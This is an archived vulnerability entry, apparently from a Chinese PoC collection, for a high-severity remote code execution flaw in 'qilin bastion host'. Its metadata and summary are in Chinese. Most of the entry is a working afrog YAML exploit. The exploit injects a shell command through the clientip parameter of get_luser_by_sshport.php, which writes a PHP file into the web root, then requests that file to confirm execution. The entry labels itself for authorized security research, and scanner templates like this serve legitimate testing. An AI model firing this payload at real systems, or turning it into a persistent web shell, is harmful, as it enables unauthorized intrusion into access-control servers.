---
title: 'qilin-bastion-host-rce: qilin bastion host rce'
cve: ''
severity: 高危
type: ''
vendor: ''
product: qilin bastion host
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/qilin-bastion-host-rce.yaml
biupoc_url: https://poc.biu.life/ti/kwUmcoOsKl8kwY7CJkWJrhIpUxXUBHbXmYzk4Y1b7w-oqmgBgT5L1EmAbkrWjtHqBKeHIUUy0480AK8
references:
- https://github.com/chaitin/xray/issues/1568
- https://cve.imfht.com/poc_detail/82d2c0cb424b1d6110c806f82f70c85078e98dda
- https://developer.volcengine.com/articles/7381546902229090314
- https://www.ddosi.org/afrog/
- https://mygit.osfipin.com/release/58275738
- https://gitextract.com/qi4L/qscan
---

# qilin-bastion-host-rce: qilin bastion host rce

> 数据来源：[BiuPoC](https://poc.biu.life/ti/kwUmcoOsKl8kwY7CJkWJrhIpUxXUBHbXmYzk4Y1b7w-oqmgBgT5L1EmAbkrWjtHqBKeHIUUy0480AK8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：qilin bastion host
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

qilin bastion host rce

## PoC

```yaml
id: qilin-bastion-host-rce

info:
  name: qilin bastion host rce
  author: For3stCo1d
  severity: high
  description: |-
    qilin bastion host rce
  tags: qilin,bastion,host,rce
  created: 2023/06/07

set:
  r2: randomLowercase(10)
rules:
  r0:
    request:
      method: GET
      path: /get_luser_by_sshport.php?clientip=1;echo%20"<?php%20echo%20md5({{r2}});unlink(__FILE__);?>">/opt/freesvr/web/htdocs/freesvr/audit/{{r2}}.php;&clientport=1
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /{{r2}}.php
    expression: response.status == 200 && response.body.bcontains(bytes(md5(r2)))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_qilin-bastion-host-rce-qilin-bastion-host-rce.yaml`](../../pocs/2025/2025_qilin-bastion-host-rce-qilin-bastion-host-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/qilin-bastion-host-rce.yaml
- https://github.com/chaitin/xray/issues/1568
- https://cve.imfht.com/poc_detail/82d2c0cb424b1d6110c806f82f70c85078e98dda
- https://developer.volcengine.com/articles/7381546902229090314
- https://www.ddosi.org/afrog/
- https://mygit.osfipin.com/release/58275738
- https://gitextract.com/qi4L/qscan
